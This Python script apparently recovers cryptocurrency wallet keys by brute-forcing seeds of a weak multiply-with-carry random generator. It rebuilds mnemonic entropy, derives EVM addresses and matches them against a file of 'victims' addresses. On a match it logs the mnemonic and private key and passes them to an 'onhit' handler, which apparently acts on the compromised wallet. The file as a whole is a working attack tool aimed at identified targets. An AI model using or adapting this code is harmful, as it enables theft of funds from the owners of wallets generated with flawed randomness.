"""Vectorised exact MWC sweep: same arithmetic as mwc_exact, numpy batched.

Gate on words[0] high bytes (0x7123) keeps ~1/65536; every candidate is still
tested, only gate passers are derived. 2.2M cand/s generation >> 577 addr/s
derivation, so the gate never binds.
"""
import os
import random
import sys
import time

import numpy as np

BASE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, BASE)
import fast_derive

M = 0xFFFFFFFF
I32 = np.int64(0xFFFFFFFF)
BASE_Z = 0x3ADE68B1
RC = 0x3ADE67B7
VICT = os.path.join(BASE, "state", "victims.bin")
OUT = os.path.join(BASE, "state", "mwc_exact_hits.tsv")

vb = open(VICT, "rb").read()
VICTIMS = {vb[i:i + 20] for i in range(0, len(vb) - 19, 20)}


def i32a(x):
    """int64 -> two's-complement signed int64 (mirror of mwc_exact.i32)."""
    return (x & I32).astype(np.uint32).view(np.int32).astype(np.int64)


def step(mz, mw, sgn):
    mz = i32a(np.int64(0x9069) * (mz & np.int64(0xFFFF)) + (mz >> np.int64(16)))
    mw = i32a(np.int64(0x4650) * (mw & np.int64(0xFFFF)) + (mw >> np.int64(16)))
    u = i32a((mz << np.int64(16)) + mw)
    val = u.astype(np.float64) / 4294967296.0 + 0.5
    return mz, mw, val * sgn


def batch(lo, hi, pat):
    """Entropy words for seeds [lo,hi) under 8-bit sign pattern `pat` (MSB first)."""
    seeds = np.arange(lo, hi, dtype=np.uint64)
    bits = [(pat >> (7 - k)) & 1 for k in range(8)]
    mw = seeds.astype(np.uint32).view(np.int32).astype(np.int64)
    words = []
    for w in range(4):
        mz = np.full(seeds.size, BASE_Z, dtype=np.int64)
        if w:
            mw = i32a(np.trunc(rcache * 4294967296.0).astype(np.int64))
        mz, mw, v1 = step(mz, mw, 1.0 if bits[2 * w] else -1.0)
        rcache = v1 * RC
        mz, mw, v2 = step(mz, mw, 1.0 if bits[2 * w + 1] else -1.0)
        words.append(i32a(np.trunc(v2 * 4294967296.0).astype(np.int64)) & I32)
    return seeds, words


def check(seeds, words, pat, hits_out=None):
    """Derive gate passers, return hits."""
    b0 = (words[0] >> np.int64(24)).astype(np.uint8)
    b1 = (words[0] >> np.int64(16)).astype(np.uint8)
    b2 = (words[0] >> np.int64(8)).astype(np.uint8)
    idx = np.nonzero((b0 == 0x71) & (b1 == 0x23) & ((b2 >> 2) == 0))[0]
    hits = 0
    for i in idx:
        ent = b"".join(int(w[i]).to_bytes(4, "big") for w in words)
        try:
            m = fast_derive.entropy_to_mnemonic(ent)
            raw, key = fast_derive.addr_from_mnemonic(m)
            a = "0x" + raw.hex()
        except Exception:
            continue
        if raw in VICTIMS:
            line = f"EVM\t{a}\t{int(seeds[i])}\t{format(pat, '08b')}\t{m}\t{key}"
            print("HIT", line, flush=True)
            open(OUT, "a", encoding="utf-8").write(line + "\n")
            hits += 1
            if hits_out is not None:
                hits_out.append(m)
    return hits


def scan(lo, hi, pat, chunk=4_000_000):
    hits = 0
    s = lo
    t0 = time.time()
    while s < hi:
        e = min(s + chunk, hi)
        seeds, words = batch(s, e, pat)
        mh = []
        hits += check(seeds, words, pat, mh)
        for m in mh:
            try:
                import onhit
                onhit.handle(m)
            except Exception as ex:
                print("onhit fail", type(ex).__name__, flush=True)
        s = e
        if (s - lo) >= chunk * 5:
            print(f"  {(s - lo) / (time.time() - t0) / 1e6:.1f}M/s hits={hits}", flush=True)
            s = hi
    return hits


if __name__ == "__main__":
    lo, hi, pat = int(sys.argv[1]), int(sys.argv[2]), int(sys.argv[3])
    t = time.time()
    h = scan(lo, hi, pat)
    print(f"DONE {hi - lo} in {time.time() - t:.1f}s hits={h}")
